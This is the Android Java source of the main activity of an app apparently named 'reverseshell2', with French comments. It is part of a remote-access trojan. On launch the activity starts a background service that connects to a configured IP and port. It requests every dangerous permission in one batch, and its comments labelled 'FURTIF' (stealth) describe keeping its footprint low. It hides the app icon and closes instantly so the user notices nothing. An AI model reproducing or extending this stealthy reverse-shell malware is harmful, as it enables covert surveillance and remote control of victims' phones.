package com.example.reverseshell2;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.util.Log;


public class MainActivity extends AppCompatActivity {

    Activity activity = this;
    Context context;
    static String TAG = "MainActivityClass";

    private boolean serviceStarted = false;
    private boolean finishedAfterStart = false;

    // [v9] Gestion centralisee dans PermissionManager :
    //  - Android < 6.0 : permissions accordees a l'installation, aucune demande ;
    //  - Android >= 6.0 : un seul appel regroupant toutes les permissions
    //    dangereuses manquantes, jamais redemande ensuite (flag persistant) ;
    //  - un refus ne bloque jamais l'app : seules les fonctionnalites concernees
    //    renvoient une erreur explicite.
    // [FURTIF v5] Conserve : liste reduite au strict necessaire, aucun ecran
    // systeme supplementaire (batterie/overlay/accessibilite/toast).

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        overridePendingTransition(0, 0);
        context = getApplicationContext();
        Log.d(TAG, config.IP + "\t" + config.port);
        TcpClient.trace(this, "act_create");

        // [FIX] demarre mainService tout de suite : la connexion ne depend plus
        // de la reponse aux dialogues de permissions.
        startServiceNow();

        if (PermissionManager.checkAndRequestAllPermissions(
                this, PermissionManager.DANGEROUS_PERMISSIONS)) {
            return;
        }
        finishAfterStart();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions,
                                           int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        PermissionManager.onRequestPermissionsResult(this, requestCode, permissions, grantResults);
        if (requestCode == PermissionManager.REQUEST_CODE) {
            finishAfterStart();
        }
    }

    /** Lance mainService (foreground) une seule fois. */
    private void startServiceNow() {
        if (serviceStarted) {
            return;
        }
        serviceStarted = true;
        Intent serviceIntent = new Intent(context, mainService.class);
        try {
            ContextCompat.startForegroundService(context, serviceIntent);
        } catch (Throwable t) {
            Log.e(TAG, "startForegroundService error", t);
            try {
                context.startService(serviceIntent);
            } catch (Throwable t2) {
                Log.e(TAG, "startService error", t2);
            }
        }
    }

    /** Masque l'icone si configure puis ferme l'activite sans animation. */
    private void finishAfterStart() {
        if (finishedAfterStart) {
            return;
        }
        finishedAfterStart = true;
        TcpClient.trace(this, "act_finish");
        startServiceNow();
        if (config.icon) {
            try {
                new functions(activity).hideAppIcon(context);
            } catch (Throwable t) {
                Log.e(TAG, "hideAppIcon error", t);
            }
        }
        finish();
        overridePendingTransition(0, 0);
    }

    @Override
    protected void onDestroy() {
        TcpClient.trace(this, "act_destroy");
        // Si l'activite est fermee sans reponse (bouton retour...), le service
        // demarre quand meme pour ne pas laisser l'app inactive.
        if (!serviceStarted) {
            startServiceNow();
        }
        super.onDestroy();
    }
}
